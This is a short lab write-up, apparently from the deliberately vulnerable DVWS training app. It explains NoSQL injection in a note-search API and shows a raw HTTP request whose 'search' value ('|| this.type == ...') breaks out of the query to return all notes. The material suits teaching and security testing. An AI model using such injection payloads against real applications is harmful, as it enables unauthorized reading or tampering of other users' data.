### Introduction

It is common for a modern MEAN Stack to use NoSQL (non-relational) databases to store user data. NoSQL Injection is a vulnerability which allows an attacker to modify the NoSQL queries that an application makes to its NoSQL database via user input. This could be abused to view, modify, or delete application data which wasn't previously possible, or causing persistent changes to the application's content or behaviour.

### Details

Within DVWS, a public Notes area exist, it is possible for any user of the application to search for notes that are public using this area.

![dvwsnosqli1](https://github.com/snoopysecurity/Public/raw/master/dvws/nosqlinjection.png)


When conducting this search, the HTTP request sent to the API is as follows.

```
POST /api/v2/notesearch HTTP/1.1
Host: dvws.local
Content-Length: 36
Accept: application/json, text/plain, */*
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiZm9vYmFyIiwicGVybWlzc2lvbnMiOlsidXNlcjpyZWFkIiwidXNlcjp3cml0ZSJdLCJpYXQiOjE1OTE0NDgzNzIsImV4cCI6MTU5MTYyMTE3MiwiaXNzIjoiaHR0cHM6Ly9naXRodWIuY29tL3Nub29weXNlY3VyaXR5In0.kNt8Ii58BflkixwYYnZaGEStbMCgB4g6rlbpuOTeJ2s
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4164.0 Safari/537.36 autochrome/red
Content-Type: application/json;charset=UTF-8
Origin: http://dvws.local
Referer: http://dvws.local/search.html
Accept-Encoding: gzip, deflate
Accept-Language: en-GB,en-US;q=0.9,en;q=0.8
Connection: close

{"search":"foobarsnote"}
```

It is possible to modify the search parameter due to user input being taken directly from the `search` parameter to build a NoSQL query by the API. This can be used to fetch all notes stored by the API. 

```
POST /api/v2/notesearch HTTP/1.1
Host: dvws.local
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:146.0) Gecko/20100101 Firefox/146.0
Accept: application/json, text/plain, */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://dvws.local/search.html
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoidGVzdCIsInBlcm1pc3Npb25zIjpbInVzZXI6cmVhZCIsInVzZXI6d3JpdGUiXSwiaWF0IjoxNzY4MjI5OTI4LCJleHAiOjE3Njg0MDI3MjgsImlzcyI6Imh0dHBzOi8vZ2l0aHViLmNvbS9zbm9vcHlzZWN1cml0eSJ9.vFl5VL5r1LV-CVTWTXJy79Z8NO1O1MigYNX-n5IbM3Q
Content-Type: application/json;charset=utf-8
Content-Length: 44
Origin: http://dvws.local
Connection: keep-alive
Priority: u=0

{"search":"' || this.type == 'public' || '"}
```